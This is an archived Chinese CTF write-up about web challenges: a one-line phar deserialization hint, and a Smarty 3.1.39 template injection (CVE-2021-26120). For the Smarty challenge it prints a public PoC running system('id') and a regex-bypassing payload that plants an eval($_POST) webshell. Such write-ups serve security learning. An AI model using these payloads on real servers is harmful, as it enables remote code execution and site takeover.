---
title: 2022虎符→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/C8x85WhYu
published_at: '2022-03-22'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: 2022红明谷初赛web
license: 版权归原作者所有
content_hash: sha256:fed61567a5127db74297693ec7d629d288b19b243839aa49f0ea2840eb67949e
---

> **原文标题**：2022虎符→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/C8x85WhYu>
> **发布日期**：2022-03-22 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

**Fan website**

没啥好说的。

搜个链子。属性里加点字符。gz。phar一把嗦

**Smarty_calculator**

www.zip下源码

题目描述是改了源码

```
{$smarty.version}
```

得到版本号3.1.39

下一个3.1.39的源码diff一下

![image-20220322161244862](https://c.img.dasctf.com/images/2022322/1647936774665-e545c7bd-a6fa-492e-80cc-b1a0e5c3126d.png)

看changelog

![image-20220322161301009](https://c.img.dasctf.com/images/2022322/1647936782072-86a0efcf-0c5e-4e41-994c-24c36e38255d.png)

Functionname的代码注入。CVE2021-26120

能搜到POC

```
{function+name='rce(){};system("id");function+'}{/function}
```

正则不允许a-z这些结尾啥的。用符号试试。对着缓存文件一点点fuzz。

用%0d绕过正则。就可以注入任意代码

![image-20220322161601135](https://c.img.dasctf.com/images/2022322/1647936963662-798a40ea-5f04-4daf-a2ac-668f560eaee9.png)

主要就`//`闭合php标签以及function闭合前面后面的大括号。`/*`多行注释

然后eval写个马。蚁键一把嗦

exp:

```php
data={function name='(){}};eval($_POST[guoke]);function a(){if(1){%0d/*'}*///{/function}&2=phpinfo();
```

下一篇：
[2022虎符→](https://guokeya.github.io/post/E7pagSEjO/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
